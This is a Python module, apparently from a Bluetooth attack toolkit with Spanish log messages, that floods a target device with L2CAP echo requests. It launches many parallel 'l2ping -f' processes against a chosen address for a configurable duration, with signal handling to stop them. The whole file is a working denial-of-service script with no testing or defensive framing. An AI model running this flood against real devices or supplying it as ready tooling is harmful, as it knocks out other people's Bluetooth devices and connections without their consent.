from ..core.utils import run_cmd, log, load_config
import asyncio
import signal
import sys

async def l2ping_flood(target, size=None, threads=None, duration=None):
    config = load_config()
    size = size or config['bluetooth']['l2ping']['default_size']
    threads = threads or config['bluetooth']['l2ping']['default_threads']
    duration = duration or config['bluetooth']['l2ping']['default_duration']
    size = max(44, min(size, 65507))

    log(f"Iniciando flood L2CAP → {target} | {size} bytes | {threads} hilos | {duration}s")

    processes = []
    stop_event = asyncio.Event()

    def signal_handler():
        stop_event.set()
    loop = asyncio.get_event_loop()
    for s in (signal.SIGINT, signal.SIGTERM):
        loop.add_signal_handler(s, signal_handler)

    async def run_process():
        cmd = ['l2ping', '-i', config['bluetooth']['interface'], '-s', str(size), '-f', target]
        proc = await asyncio.create_subprocess_exec(*cmd)
        processes.append(proc)
        await proc.wait()

    tasks = [asyncio.create_task(run_process()) for _ in range(threads)]
    log(f"{threads} procesos iniciados")

    try:
        for _ in range(duration):
            if stop_event.is_set():
                break
            await asyncio.sleep(1)
            alive = sum(1 for p in processes if p.returncode is None)
            print(f"[i] Procesos vivos: {alive}/{threads}", end='\r')
        await asyncio.sleep(1)
    except asyncio.CancelledError:
        pass
    finally:
        for p in processes:
            try:
                p.terminate()
            except:
                pass
        await asyncio.gather(*tasks, return_exceptions=True)
        log("Flood detenido.")